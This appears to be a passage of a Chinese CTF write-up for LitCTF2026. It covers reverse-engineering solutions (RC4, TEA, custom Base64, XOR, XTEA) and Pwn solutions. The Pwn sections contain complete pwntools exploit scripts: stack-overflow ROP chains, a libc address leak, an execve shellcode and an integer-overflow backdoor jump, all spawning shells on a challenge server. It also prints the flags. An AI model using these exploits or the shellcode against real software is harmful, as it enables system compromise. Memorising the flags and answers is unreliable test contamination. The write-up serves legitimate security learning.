def crypt(data: bytes) -> bytes:
    S = list(range(64))
    K = [key[i % len(key)] for i in range(64)]

    j = 0
    for i in range(64):
        j = (j + S[i] + K[i]) % 64
        S[i], S[j] = S[j], S[i]

    out = bytearray(data)
    i = 0
    j = 0
    for pos in range(len(out)):
        i = (i + 1) % 64
        old_si = S[i]
        j = (j + old_si) % 64
        S[i], S[j] = S[j], S[i]
        ks = (S[(S[i] + old_si) & 0x3f] + S[i]) & 0xff
        out[pos] ^= ks
    return bytes(out)

plain = crypt(cipher)
print(plain)
print(crypt(plain) == cipher)
```

![image-20260523160404169](./images/60.webp)

flag为：

```
LitCTF{rev05_rc4_variant_64!}
```

### [LitCTF2026] lit_tea_standard

题目描述：

```
程序把你输入的 flag 做 PKCS#7 填充 到 8 字节倍数，再按 8 字节一块 做 标准 TEA（32 轮，delta = 0x9E3779B9），与内存中的密文逐字节比较。密钥 k[0..3] 以 4×uint32 形式存放在 .rdata。
```

经典tea

字符串没啥重要的直接看main函数：

![image-20260523161217858](./images/61.webp)

![image-20260523161229176](./images/62.webp)

`v6 = v5 & 7` 是求 `len mod 8`，`v7 = v5 + 8 - v6` 是把长度补到下一个 8 的倍数Buf1[v5++] = 8 - v6是把 pad 值连续写到末尾。同时要求：

```
if ( v7 != 32 )
  goto LABEL_13;
```

32 字节

```
v8 = Buf1;
  do
  {
    v9 = *(_DWORD *)v8;
    v10 = *((_DWORD *)v8 + 1);
    for ( i = 0; i != -957401312; v10 += (i + v9) ^ ((v9 >> 5) - 559038737) ^ (16 * v9 - 889275714) )
    {
      i -= 1640531527;
      v9 += (i + v10) ^ ((v10 >> 5) - 1341448704) ^ (16 * v10 - 1591939156);
    }
    *(_DWORD *)v8 = v9;
    *((_DWORD *)v8 + 1) = v10;
    v8 += 8;
  }
  while ( v8 != &v13 );
```

1. 每次从 `v8` 取两个 `DWORD`
2. 每轮先更新 `v9`，再更新 `v10`
3. 两个更新式都长成：
   `((x << 4) +/- K1) ^ (x + sum) ^ ((x >> 5) +/- K2)`
4. `i` 每轮变化一次，最后比较终止值

   标准的32轮tea。

   在 32 位无符号整数里：

   x - C = x + (2^32 - C)

   所以可以直接把这些减法常量还原回真正的 TEA key：

   ```
   k0 = 0x100000000 - 0x5EE31054 = 0xA11CEFAC
   k1 = 0x100000000 - 0x4FF4E200 = 0xB00B1E00
   k2 = 0x100000000 - 0x35014542 = 0xCAFEBABE
   k3 = 0x100000000 - 0x21524111 = 0xDEADBEEF
   ```

   所以：

   ```
   k0 = 0xA11CEFAC
   k1 = 0xB00B1E00
   k2 = 0xCAFEBABE
   k3 = 0xDEADBEEF
   ```

   后面：

   ```
     if ( !memcmp_0(Buf1, &g_cipher, 0x20u) )
       {
         puts_0("Good!");
         return 0;
       }
       else
       {
   LABEL_13:
         puts_0("Wrong!");
       }
   ```

   ![image-20260523163418904](./images/63.webp)

   读取这些字节：

   ```
   ed ef 21 fe b7 9b 3c b0
   1e 93 72 e2 02 3e 29 bc
   36 f7 0c 92 2e 5a ae 46
   44 fa 45 25 1a e5 8c 87
   ```

   这就是最终拿来比较的目标密文。

   接下来只需要写一个标准 TEA 解密脚本：

   ```
   from struct import unpack, pack

   cipher = bytes.fromhex(
       "ed ef 21 fe b7 9b 3c b0"
       " 1e 93 72 e2 02 3e 29 bc"
       " 36 f7 0c 92 2e 5a ae 46"
       " 44 fa 45 25 1a e5 8c 87"
   )

   k = [0xA11CEFAC, 0xB00B1E00, 0xCAFEBABE, 0xDEADBEEF]
   DELTA = 0x9E3779B9
   MASK = 0xFFFFFFFF

   def tea_decrypt_block(block):
       v0, v1 = unpack("<2I", block)
       total = (DELTA * 32) & MASK
       for _ in range(32):
           v1 = (v1 - (((v0 << 4) + k[2]) ^ (v0 + total) ^ ((v0 >> 5) + k[3]))) & MASK
           v0 = (v0 - (((v1 << 4) + k[0]) ^ (v1 + total) ^ ((v1 >> 5) + k[1]))) & MASK
           total = (total - DELTA) & MASK
       return pack("<2I", v0, v1)

   plain = b"".join(tea_decrypt_block(cipher[i:i + 8]) for i in range(0, len(cipher), 8))
   print(plain)
   print(plain[:-plain[-1]])
   ```

   得到flag:

   ![image-20260523163532949](./images/64.webp)

flag为：

```
LitCTF{rev03_tea_standard!!}
```

### [LitCTF2026] lit_b64_alphabet

题目描述：

```
程序把你输入的 flag 按标准 Base64 的分组方式编码，但 64 个输出字符的字母表 不是 RFC 默认顺序，而是程序里保存的一串置换。比对对象是内存中的 期望密文字符串。
```

![image-20260523163748495](./images/65.webp)

```
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v3; // ebx
  size_t v5; // rax
  unsigned __int64 v6; // rsi
  char *v7; // r9
  char *v8; // rcx
  size_t v9; // r11
  __int64 v10; // rbp
  unsigned __int64 v11; // r8
  char v12; // al
  int v13; // r10d
  int v14; // edx
  unsigned int v15; // eax
  unsigned int v16; // edx
  char Str1[512]; // [rsp+20h] [rbp-438h] BYREF
  char Str[568]; // [rsp+220h] [rbp-238h] BYREF

  _main();
  _mingw_printf("input your flag: ");
  v3 = _mingw_scanf("%511s", Str);
  if ( v3 == 1 )
  {
    v5 = strlen(Str);
    v6 = v5;
    if ( v5 )
    {
      v7 = Str;
      v8 = Str1;
      v9 = v5;
      v10 = 4;
      v11 = 0;
      while ( 1 )
      {
        v13 = 0;
        if ( v11 + 1 < v6 )
          v13 = (unsigned __int8)v7[1];
        v14 = 0;
        if ( v11 + 2 < v6 )
          v14 = (unsigned __int8)v7[2];
        v15 = (v13 << 8) | ((unsigned __int8)*v7 << 16);
        v16 = v15 | v14;
        *v8 = g_alphabet[v15 >> 18];
        v8[1] = g_alphabet[(v15 >> 12) & 0x3F];
        if ( v9 == 3 )
        {
          v8[2] = g_alphabet[(v16 >> 6) & 0x3F];
          v12 = g_alphabet[v16 & 0x3F];
        }
        else
        {
          v8[2] = v9 == 2 ? g_alphabet[(v16 >> 6) & 0x3F] : 61;
          v12 = 61;
        }
        v8[3] = v12;
        v11 += 3LL;
        v7 += 3;
        v8 += 4;
        v9 -= 3LL;
        if ( v11 >= v6 )
          break;
        v10 += 4;
      }
    }
    else
    {
      v10 = 0;
    }
    Str1[v10] = 0;
    if ( !strcmp(Str1, "zjA5lToj9PUAGn2O+v6TRPosgYWB6noyGjhBgjfwyl==") )
    {
      puts_0("Good!");
      return 0;
    }
    else
    {
      puts_0("Wrong!");
    }
  }
  else
  {
    puts_0("Wrong!");
    return 1;
  }
  return v3;
}
```

从main函数可以看出：

```
zjA5lToj9PUAGn2O+v6TRPosgYWB6noyGjhBgjfwyl==
```

是密文。

```
2KuEphj84USZF67iloxzfYd+MrDgRG9yLwBnHAXcJq3eCN/s1bOQ5TvPa0tVkWmI
```

是 64 字符字母表。

直接扔cyberchef得到flag:

![image-20260523164148966](./images/66.webp)

flag为：

```
LitCTF{rev02_custom_b64_table!}
```

### [LitCTF2026] lit_xor_chain

题目描述：

```
程序读入一行字符串，对 每个字节 先做异或常数、再加常数，再与内存里的 期望数组 逐字节比较。逻辑与常见逆向入门讲义中的「循环 + xor + add + 数组比对」一致。
```

看main函数：

![image-20260523164402649](./images/67.webp)

![image-20260523164906687](./images/68.webp)

字节：

```
23 40 2b 16 0b 19 2e 25 3c 29 67 68 12 2f 42 25
12 2b 3f 3c 41 12 38 3b 3b 12 42 3e 78 34 00 00
```

目标数组就是：

```
expected = [
    0x23, 0x40, 0x2b, 0x16, 0x0b, 0x19, 0x2e, 0x25, 0x3c, 0x29,
    0x67, 0x68, 0x12, 0x2f, 0x42, 0x25, 0x12, 0x2b, 0x3f, 0x3c,
    0x41, 0x12, 0x38, 0x3b, 0x3b, 0x12, 0x42, 0x3e, 0x78, 0x34,
]
```

程序做的是：

```
((input[i] ^ 0x52) + 0x05) == expected[i]
```

逆回来是：

```
input[i] = (expected[i] - 0x05) ^ 0x52
```

脚本：

```
expected = [
    0x23, 0x40, 0x2b, 0x16, 0x0b, 0x19, 0x2e, 0x25, 0x3c, 0x29,
    0x67, 0x68, 0x12, 0x2f, 0x42, 0x25, 0x12, 0x2b, 0x3f, 0x3c,
    0x41, 0x12, 0x38, 0x3b, 0x3b, 0x12, 0x42, 0x3e, 0x78, 0x34,
]

flag = bytes((((b - 5) & 0xff) ^ 0x52) for b in expected)
print(flag.decode())
```

![image-20260523165156581](./images/69.webp)

flag为：

```
LitCTF{rev01_xor_then_add_ok!}
```

### [LitCTF2026] lit_xtea_tweak

题目描述：

```
流程与「分组 + 填充 + 分块加密」类似 XTEA，但轮常数 delta 被换成 0xDEADBEEF（标准文献里常见的是 0x9E3779B9）。若直接套用网上搜到的 XTEA 脚本而不改 delta，解密会失败。
```

主函数：

![image-20260523165505396](./images/70.webp)

![image-20260523165517524](./images/71.webp)

``` v6 = len & 7``v7 = len + 8 - v6 ```循环写入 `8 - v6`。要求填充后的总长度必须是 `32` 字节。之后每 8 字节作为一组，拆成两个 `uint32` 进入 32 轮加密循环。最后把结果和 `g_cipher` 做 `memcmp`。

![image-20260523170237552](./images/72.webp)

```
for ( i = 0; i != -709370400; v10 += (g_key[(i >> 11) & 3] + i) ^ (v9 + ((v9 >> 5) ^ (16 * v9))) )
{
  v9 += (g_key[i & 3] + i) ^ (v10 + ((v10 >> 5) ^ (16 * v10)));
  i -= 559038737;
}
```

559038737的十六进制为0x21524111。注意它在汇编里对应的是：

```
140001536  sub eax, 21524111h
```

在 32 位无符号整数里：0 - 0x21524111 == 0xDEADBEEF

也就是说，这里每轮实际加上的常数不是标准 XTEA 的 `0x9E3779B9`，而是delta = 0xDEADBEEF这就是tweak的意思。

![image-20260523170502006](./images/73.webp)

g_key和g_cipher都有了

```
g_cipher =
e3 ee 1e e7 d3 a7 96 6f
c6 a7 b9 e1 b9 4e 67 86
5f 03 04 a6 db bb b9 40
56 3a f7 9e ee 64 d4 06

g_key =
11 11 11 11
22 22 22 22
33 33 33 33
44 44 44 44
```

按小端 `uint32` 解释，密钥就是：

```
0x11111111, 0x22222222, 0x33333333, 0x44444444
```

脚本：

```
from struct import unpack, pack

cipher = bytes.fromhex(
    "e3ee1ee7d3a7966f"
    "c6a7b9e1b94e6786"
    "5f0304a6dbbbb940"
    "563af79eee64d406"
)

key = [0x11111111, 0x22222222, 0x33333333, 0x44444444]
delta = 0xDEADBEEF

def dec_block(block):
    v0, v1 = unpack("<2I", block)
    total = (delta * 32) & 0xffffffff
    for _ in range(32):
        v1 = (
            v1
            - ((((v0 << 4) & 0xffffffff) ^ (v0 >> 5)) + v0
               ^ ((total + key[(total >> 11) & 3]) & 0xffffffff))
        ) & 0xffffffff
        total = (total - delta) & 0xffffffff
        v0 = (
            v0
            - ((((v1 << 4) & 0xffffffff) ^ (v1 >> 5)) + v1
               ^ ((total + key[total & 3]) & 0xffffffff))
        ) & 0xffffffff
    return pack("<2I", v0, v1)

plain = b"".join(dec_block(cipher[i:i + 8]) for i in range(0, len(cipher), 8))
pad = plain[-1]
flag = plain[:-pad]
print(flag.decode())
```

得到flag:

```
LitCTF{rev04_xtea_delta_twk!}
```

![image-20260523170650774](./images/74.webp)

## Pwn

### [LitCTF2026] lit_ret2text32

题目描述：

```
欢迎来到 Pwn 的世界！这是一道最基础的32位栈溢出题目。
程序里藏着一扇后门，只要你能让程序"走错一步"，它就会为你打开 shell 之门。
```

main.c：

![](./images/75.webp)

另一个文件拖入IDA。看main函数：

![image-20260523175654544](./images/76.webp)

vuln应该是漏洞点。

![image-20260523175746048](https://cdn.jsdelivr.net/gh/simple9656/phpto@main/images/image-20260523175746048.png)

看backdoor函数。

只要地址调到这个函数，执行这个语句。

看vuln()：

![image-20260523175909095](./images/77.webp)

这是栈溢出，栈上缓冲区 `buf` 很小，`read(0, buf, 0x200)` 却允许读入 `0x200` 字节

![image-20260523180058114](./images/78.webp)

buf，buf = byte ptr -38h

缓冲区起点不是 `ebp-0x30`，而是 `ebp-0x38`

所以从 `buf` 起始位置到返回地址的真实距离应当按下面算：

```
0x38  到 saved ebp
+0x04 到 return address
=0x3c = 60
```

因此正确偏移是 `60`，不是 `52`。

最短利用链就是：

```
"A" * 60 + p32(0x08049213)
```

也就是用 `60` 字节填满到返回地址前的位置，把返回地址覆盖成 `backdoor`，程序从 `vuln()` 返回时直接跳进 `system("/bin/sh")`

exp:

```
from pwn import *

HOST = "challenge.cyclens.tech"
PORT = 30156
BACKDOOR = 0x08049213
OFFSET = 60

def start():
    if args.LOCAL:
        return process("./ret2text32")
    return remote(HOST, PORT)

def main():
    io = start()
    io.recvuntil(b"Input: ")
    payload = b"A" * OFFSET + p32(BACKDOOR)
    io.sendline(payload)
    io.sendline(b"cat /flag")
    io.interactive()

if __name__ == "__main__":
    main()
```

![image-20260523185458761](./images/79.webp)

flag为：

```
flag{tzylhcwd-yln7-4ch-8lvg-zurh20y5haosw}
```

### [LitCTF2026] lit_ret2libc

题目描述：

```
这个程序里没有后门，但它调用了一些标准库函数。
当你无法直接找到 system() 或 /bin/sh 时，libc 就是你最好的朋友。
你能从程序的"记忆"中读取 libc 的秘密，并借用它的力量打开 shell 吗？
```

main.c

![image-20260523181832156](./images/80.webp)

![image-20260523181843326](./images/81.png)

`buf` 只有 64 字节，但 `read()` 读了 `0x200`，这是标准栈溢出。程序专门内嵌了 `pop rdi; ret` gadget，ROP 门槛非常低。`leak_value(void **addr)` 会把传入地址解引用后打印出来，这相当于给了一个“任意地址读 8 字节”的泄露原语。

![image-20260523182053990](./images/82.webp)

`buf` 在 `[rbp-0x40]`，返回地址在 `[rbp+8]`，所以覆盖返回地址的偏移是：

```
0x40 + 0x8 = 0x48 = 72
```

构造链：

```
'A' * 72 + pop_rdi + puts_got + leak_value + vuln
```

但这在远端会崩。

原因是 AMD64 System V ABI 要求函数调用前栈 16 字节对齐，而 `leak_value()` 内部会再调用 `printf()`。如果栈没对齐，`printf()` 这类 libc 函数很容易直接炸掉。

所以第一阶段正确链应该是：

```
'A' * 72
+ ret
+ pop rdi
+ puts@got
+ leak_value
+ ret
+ vuln
```

第一个 `ret` 用来给 `leak_value()` 做栈对齐，第二个 `ret` 用来保证重新进入 `vuln()` 时也保持正常的调用栈形态。

我们先泄露几个 GOT 表项，确认远端 libc 版本。下面脚本会在同一个进程里依次泄露 `puts`、`printf`、`read`、`setvbuf`：

```
from pwn import *

context.binary = elf = ELF("./ret2libc")
rop = ROP(elf)

HOST, PORT = "challenge.cyclens.tech", 30907
OFFSET = 72
RET = rop.find_gadget(["ret"]).address
POP_RDI = elf.symbols["gadget_pop_rdi"]
LEAK_VALUE = elf.symbols["leak_value"]
VULN = elf.symbols["vuln"]

io = remote(HOST, PORT)
io.recvuntil(b"Tell me your name: ")

for name in ["puts", "printf", "read", "setvbuf"]:
    payload = flat(
        b"A" * OFFSET,
        RET,
        POP_RDI,
        elf.got[name],
        LEAK_VALUE,
        RET,
        VULN,
    )
    io.sendline(payload)
    line = io.recvline().decode().strip()
    print(name, line)
    io.recvuntil(b"Tell me your name: ")

io.close()
```

![image-20260523182501672](./images/83.webp)

拿到这些泄露后，直接丢给 [libc.rip](https://libc.rip/) 即可。

```
{
  "symbols": {
    "puts": "0x723389479e50",
    "printf": "0x7233894596f0",
    "read": "0x72338950d850",
    "setvbuf": "0x72338947a5f0"
  }
}
```

得到版本：libc6_2.35-0ubuntu3.13_amd64

确定 libc 版本后，真正打 shell 只需要在“同一个连接、同一个进程”里再泄露一次 `puts`，算出这次实例的 libc 基址，然后发第二阶段 ROP。

```
from pwn import *

context.binary = elf = ELF("./ret2libc")
rop = ROP(elf)

HOST, PORT = "challenge.cyclens.tech", 30907
OFFSET = 72

RET = rop.find_gadget(["ret"]).address
POP_RDI = elf.symbols["gadget_pop_rdi"]
LEAK_VALUE = elf.symbols["leak_value"]
VULN = elf.symbols["vuln"]

PUTS_OFF = 0x80E50
SYSTEM_OFF = 0x50D70
BINSH_OFF = 0x1D8678

io = remote(HOST, PORT)
io.recvuntil(b"Tell me your name: ")

payload1 = flat(
    b"A" * OFFSET,
    RET,
    POP_RDI,
    elf.got["puts"],
    LEAK_VALUE,
    RET,
    VULN,
)
io.sendline(payload1)

line = io.recvline().strip()
puts_addr = int(line.split(b"0x")[1], 16)
libc_base = puts_addr - PUTS_OFF
system_addr = libc_base + SYSTEM_OFF
binsh_addr = libc_base + BINSH_OFF

print(f"puts@libc = {puts_addr:#x}")
print(f"libc_base = {libc_base:#x}")
print(f"system    = {system_addr:#x}")
print(f"/bin/sh   = {binsh_addr:#x}")

io.recvuntil(b"Tell me your name: ")

payload2 = flat(
    b"A" * OFFSET,
    RET,
    POP_RDI,
    binsh_addr,
    system_addr,
)
io.sendline(payload2)

io.sendline(b"cat /flag*")
io.interactive()
```

![image-20260523182717023](./images/84.webp)

flag为：

```
flag{9gwslki3-1kh2-4hc-8gie-b19tdtdnqtsyr}
```

### [LitCTF2026] lit_ret2syscall32

题目描述：

```
这是一台32位的古老机器，没有 system()，没有 /bin/sh，连 libc 都沉默不语。
但每一个程序都能向内核祈祷——通过中断门 int 0x80。
你能唤醒这台机器最深层的系统调用之力吗？
```

![image-20260523183209636](./images/85.webp)

![image-20260523183243288](./images/86.webp)

![image-20260523183411982](./images/87.webp)

buf只有 64 字节，但 read() 读了 0x200，存在标准栈溢出。`.data/.bss` 里还有一个可写的 `data_buf`。

![image-20260523191849291](./images/88.webp)

虽然 C 里写的是 `char buf[64]`，但编译后实际给这个缓冲区留了 `0x48` 字节栈空间。返回地址位于 `[ebp+4]`，因此覆盖返回地址的偏移是：

```
0x48 + 4 = 0x4c = 76
```

也就是说，前 76 字节用来填充，后面就是我们的 ROP 链。

![image-20260523192009742](./images/89.png)

这些是构造链的关键。

有了它们，就能把任意 4 字节内容写到指定内存，再触发系统调用。

32 位 Linux 下，`execve` 的系统调用号是 `11`，也就是：

```
eax = 11
ebx = filename
ecx = argv
edx = envp
```

所以这题最终目标就是把寄存器摆成：

```
eax = 11
ebx = data_buf            -> "/bin//sh\x00"
ecx = 0
edx = 0
```

然后执行一次 `int 0x80`。

程序里没有现成的 `/bin/sh` 字符串，所以要自己写。因为 `mov [edx], eax` 每次能写 4 字节，最方便的办法就是拆成三段：

```
data_buf     <- "/bin"
data_buf+4   <- "//sh"
data_buf+8   <- "\x00\x00\x00\x00"
```

对应的ROP 思路如下：

```
pop edx ; ret      -> edx = data_buf
pop eax ; ret      -> eax = "/bin"
mov [edx], eax     -> 写入前 4 字节

pop edx ; ret      -> edx = data_buf + 4
pop eax ; ret      -> eax = "//sh"
mov [edx], eax     -> 写入后 4 字节

pop edx ; ret      -> edx = data_buf + 8
pop eax ; ret      -> eax = 0
mov [edx], eax     -> 写入字符串结尾 0
```

之所以常写成 `"/bin//sh"` 而不是 `"/bin/sh"`，只是为了凑整 8 个字节，便于按 4 字节一组写入；Linux 会把它当成同一个路径处理。

写完字符串以后，继续设置寄存器：

```
pop ecx ; pop ebx ; ret   -> ecx = 0, ebx = data_buf
pop edx ; ret             -> edx = 0
pop eax ; ret             -> eax = 11
int 0x80
```

注意这里虽然题目给了单独的 `pop ebx ; ret`，但用 `pop ecx ; pop ebx ; ret` 更省链长，因为 `execve` 本来就需要 `ecx = 0`。

把前面的步骤合起来，最终 ROP 链结构就是：

```
"A" * 76
+ pop_edx
+ data_buf
+ pop_eax
+ "/bin"
+ mov_[edx]_eax
+ pop_edx
+ data_buf+4
+ pop_eax
+ "//sh"
+ mov_[edx]_eax
+ pop_edx
+ data_buf+8
+ pop_eax
+ 0
+ mov_[edx]_eax
+ pop_ecx_ebx
+ 0
+ data_buf
+ pop_edx
+ 0
+ pop_eax
+ 11
+ int_0x80
```

exp:

```python
from pwn import *

context.binary = elf = ELF("./ret2syscall32")
context.arch = "i386"

HOST = "challenge.cyclens.tech"
PORT = 31342

OFFSET = 76
DATA_BUF = elf.symbols["data_buf"]

POP_EAX = elf.symbols["gadget_pop_eax"]
POP_ECX_EBX = elf.symbols["gadget_pop_ecx_ebx"]
POP_EDX = elf.symbols["gadget_pop_edx"]
MOV_EDX_EAX = elf.symbols["gadget_mov_edx_eax"]
INT_80 = elf.symbols["gadget_int_0x80"]

payload = flat(
    b"A" * OFFSET,
    POP_EDX, DATA_BUF,
    POP_EAX, b"/bin",
    MOV_EDX_EAX,
    POP_EDX, DATA_BUF + 4,
    POP_EAX, b"//sh",
    MOV_EDX_EAX,
    POP_EDX, DATA_BUF + 8,
    POP_EAX, 0,
    MOV_EDX_EAX,
    POP_ECX_EBX, 0, DATA_BUF,
    POP_EDX, 0,
    POP_EAX, 11,
    INT_80,
)

io = remote(HOST, PORT)
io.recvuntil(b"Input: ")
io.send(payload)
io.sendline(b"cat /flag")
io.interactive()
```

![image-20260523192632775](./images/90.webp)

flag为：

```
flag{mvtqqyq0-hzhq-40w-8zsj-cuac2bvaunmyy}
```

### [LitCTF2026] lit_ropchain

题目描述：

```
程序里的碎片散落一地，没有现成的钥匙能打开 shell 之门。
你需要像拼图大师一样，把一个个小小的代码碎片（gadgets）拼接起来，
先读取 "bin/sh" 到内存，再召唤 system 之力。
```

![image-20260523192845833](./images/91.webp)

![image-20260523192854829](./images/92.png)

![image-20260523192900352](./images/93.png)

1. `buf` 只有 64 字节，但 `read()` 读入了 `0x200`，是标准栈溢出。
2. 程序故意内嵌了 `pop rdi`、`pop rsi`、`pop rdx`，等于把 ROP 需要的核心拼图直接送到了面前。
3. 程序会引用 `system("echo hello")`，所以 ELF 里天然存在 `system@plt`，不需要泄露 libc 再 ret2libc。

   `vuln()` 中缓冲区大小是 64 字节，保存的 `rbp` 是 8 字节，因此返回地址偏移就是：72

   也就是 payload 前面先填 `b"A" * 72` 即可覆盖 RIP。

整体思路非常直接：

1. 用 72 字节填充覆盖返回地址。
2. ROP 调一次 `read(0, bss, 8)`，把 `"/bin/sh\x00"` 写到 `.bss`。
3. 再把 `rdi` 设成 `.bss` 地址，调用 `system@plt`。

对应链子如下：

```
'A' * 72
+ ret
+ pop rdi ; ret
+ 0
+ pop rsi ; ret
+ bss_addr
+ pop rdx ; ret
+ 8
+ read@plt
+ ret
+ pop rdi ; ret
+ bss_addr
+ system@plt
```

脚本

```
from pwn import *

context.binary = elf = ELF("./ropchain")
context.arch = "amd64"

HOST = "challenge.cyclens.tech"
PORT = 30137

POP_RDI = 0x401166
POP_RSI = 0x40116B
POP_RDX = 0x401170
RET = 0x40101A

def build_payload():
    bss = elf.symbols["bss_buf"] + 0x80
    return flat(
        b"A" * 72,
        RET,
        POP_RDI,
        0,
        POP_RSI,
        bss,
        POP_RDX,
        8,
        elf.plt["read"],
        RET,
        POP_RDI,
        bss,
        elf.plt["system"],
    )

io = remote(HOST, PORT)
io.recvuntil(b"Input: ")
io.send(build_payload())
io.send(b"/bin/sh\x00")
io.sendline(b"cat /flag")
print(io.recvrepeat(2).decode())
io.close()
```

![image-20260523193409889](./images/94.webp)

flag为：

```
flag{ipoe9nnc-vgci-4gw-8g0h-a8sth6hobegiy}
```

### [LitCTF2026] lit_integer_overflow

题目描述：

```
程序说它会读取你指定长度的数据，但这个长度检查真的安全吗？
当数学的边界被打破，栈上的秘密就将暴露无遗。
听说程序里藏着一个神秘的后门，你能找到它吗？
```

![image-20260523193038810](./images/95.webp)

![image-20260523193052644](./images/96.png)

1. `size` 是有符号 `int`。
2. 程序虽然检查了 `size >= 0 && size <= 63`，但即使不满足也照样继续执行 `read()`。
3. `read()` 的第三个参数被强转为 `unsigned int`，所以输入 `-1` 会变成 `0xffffffff`。

这意味着只要输入负数，就能让 `read()` 向 `buf[64]` 里写入远超边界的数据，形成栈溢出。

从符号表可以直接拿到后门地址：0x4011d7

![image-20260523193846122](./images/97.webp)

`read()` 实际写入的位置是 `[rbp-0x40]`，也就是一个 64 字节缓冲区。返回地址在 `[rbp+8]`，因此覆盖返回地址所需偏移是：

```
0x40 + 0x8 = 0x48 = 72
```

先单独发送负数，触发超大读取，发送-1.

程序会进入错误分支并打印：Invalid size! But I’ll still read it anyway…

再单独发送payload:

```
payload = b"A" * 72 + p64(0x40101A) + p64(0x4011D7)
```

`72` 是覆盖到返回地址的偏移。

`0x40101A` 是一个单独的 `ret` gadget，用来做栈对齐。

`0x4011D7` 是 `backdoor()` 地址。

脚本：

```
from pwn import *

context.binary = elf = ELF("./integer_overflow")

HOST = "challenge.cyclens.tech"
PORT = 31757

OFFSET = 72
RET = 0x40101A
BACKDOOR = elf.symbols["backdoor"]

io = remote(HOST, PORT)
io.recvuntil(b"(0-63): ")
io.sendline(b"-1")
io.recvuntil(b"Invalid size! But I'll still read it anyway...\n")

payload = flat(
    b"A" * OFFSET,
    RET,
    BACKDOOR,
)

io.send(payload)
io.interactive()
```

![image-20260523194257299](./images/98.webp)

flag为：

```
flag{egw6xmta-mae1-4ko-8jop-6bt7ffxx6c6ap}
```

### [LitCTF2026] lit_ret2shellcode

题目描述：

```
这是一个古老的工坊，工匠们在这里直接在栈上刻写代码。
传说栈上的墨迹还未干涸，代码就能直接运行。
你能在这块可执行的栈上写下属于你的咒语，并让它执行吗？
```

![image-20260523191046241](./images/99.png)

![image-20260523191243569](./images/100.webp)

程序在 `vuln()` 中定义了一个栈缓冲区。

随后直接：read(0, buf, 0x200);

这会把最多 `0x200` 字节写进只有 100 字节的缓冲区，造成经典栈溢出。

同时程序还主动泄露了栈上 `buf` 的地址。printf(“Here is a hint for you: buf is at %p\n”, buf);

因此利用链非常直接：

1. 读取程序输出，拿到 `buf` 地址。
2. 将 amd64 shellcode 写入 `buf`。
3. 用填充覆盖到返回地址。
4. 将返回地址改成泄露出的 `buf` 地址。
5. 函数返回后跳到栈上执行 shellcode，拿到 shell。

   payload:payload = shellcode.ljust(120, b”A”) + p64(buf_addr)

   脚本：

   ```
   from pwn import *
   import sys

   HOST = "challenge.cyclens.tech"
   PORT = 32232
   BIN_PATH = "./ret2shellcode"
   OFFSET = 120

   SHELLCODE = bytes.fromhex(
       "4831f65648bf2f62696e2f2f736857545f6a3b58990f05"
   )

   def start():
       if len(sys.argv) > 1 and sys.argv[1] == "local":
           return process(BIN_PATH)
       return remote(HOST, PORT)

   def build_payload(buf_addr: int) -> bytes:
       return SHELLCODE.ljust(OFFSET, b"A") + p64(buf_addr)

   def main():
       context.clear(arch="amd64", os="linux")
       io = start()

       io.recvuntil(b"buf is at ")
       buf_addr = int(io.recvline().strip(), 16)
       io.recvuntil(b"Leave your mark on the stack: ")

       payload = build_payload(buf_addr)
       io.send(payload)
       sleep(0.2)
       io.sendline(b"cat /flag || cat /flag.txt || cat /app/flag*")
       io.interactive()

   if __name__ == "__main__":
       main()
   ```

   ![image-20260523190106384](./images/101.webp)

flag为：

```
flag{i6mbkmak-lg2l-4zy-8jdy-srdzelt2wshre}
```
